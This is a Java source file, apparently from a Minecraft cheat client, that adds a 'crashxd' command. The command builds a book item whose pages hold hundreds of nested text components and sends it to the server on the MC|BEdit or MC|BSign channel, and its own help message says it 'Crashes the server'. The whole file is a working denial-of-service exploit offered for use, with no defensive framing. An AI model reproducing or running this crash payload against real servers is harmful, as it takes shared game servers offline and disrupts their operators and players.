package net.augustus.commands.impl;

import io.netty.buffer.Unpooled;
import net.augustus.commands.Command;
import net.minecraft.unmapped.C_04635774;
import net.minecraft.unmapped.C_19596493;
import net.minecraft.unmapped.C_74087615;
import net.minecraft.unmapped.C_74891195;
import net.minecraft.unmapped.C_79370641;
import net.minecraft.unmapped.C_88708284;
import net.minecraft.unmapped.C_97448347;
import org.apache.commons.lang3.RandomStringUtils;

public class CrashCommand extends Command {
   public CrashCommand() {
      super("crashxd");
   }

   @Override
   public void commandAction(String[] args, String rawMessage) {
      int n = 850;
      if (args.length > 1) {
         try {
            n = Integer.parseInt(args[1]);
         } catch (Exception e) {
            this.sendChat("§7" + this.getCommand() + " [§2Strength (default 850)§7]");
            return;
         }
      }

      StringBuilder sb = new StringBuilder();
      sb.append("{");

      for (int i = 0; i < n; i++) {
         sb.append("extra:[{");
      }

      for (int j = 0; j < n; j++) {
         sb.append("text:a}],");
      }

      sb.append("text:a}");
      C_88708284 stack = new C_88708284(C_97448347.f_96948059);
      C_74087615 tag = new C_74087615();
      C_79370641 tagList = new C_79370641();

      for (int k = 0; k < 2; k++) {
         tagList.m_43125067(new C_74891195(sb.toString()));
      }

      tag.m_91017064("author", RandomStringUtils.random(20));
      tag.m_91017064("title", RandomStringUtils.random(20));
      tag.m_41884431("resolved", (byte)1);
      tag.m_21770494("pages", tagList);
      stack.m_71422766(tag);
      C_04635774 buf = new C_04635774(Unpooled.buffer());
      buf.m_68255848(stack);
      String str3;
      if (Math.random() > 0.5) {
         str3 = "MC|BEdit";
      } else {
         short s = 21851;
         str3 = "MC|BSign";
      }

      mc.m_55181026().m_43500316(new C_19596493(str3, buf));
      this.sendChat("XDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDD");
   }

   @Override
   public void helpMessage() {
      this.sendChat("§c" + this.getCommand() + "§7 (Crashes the server)");
   }
}
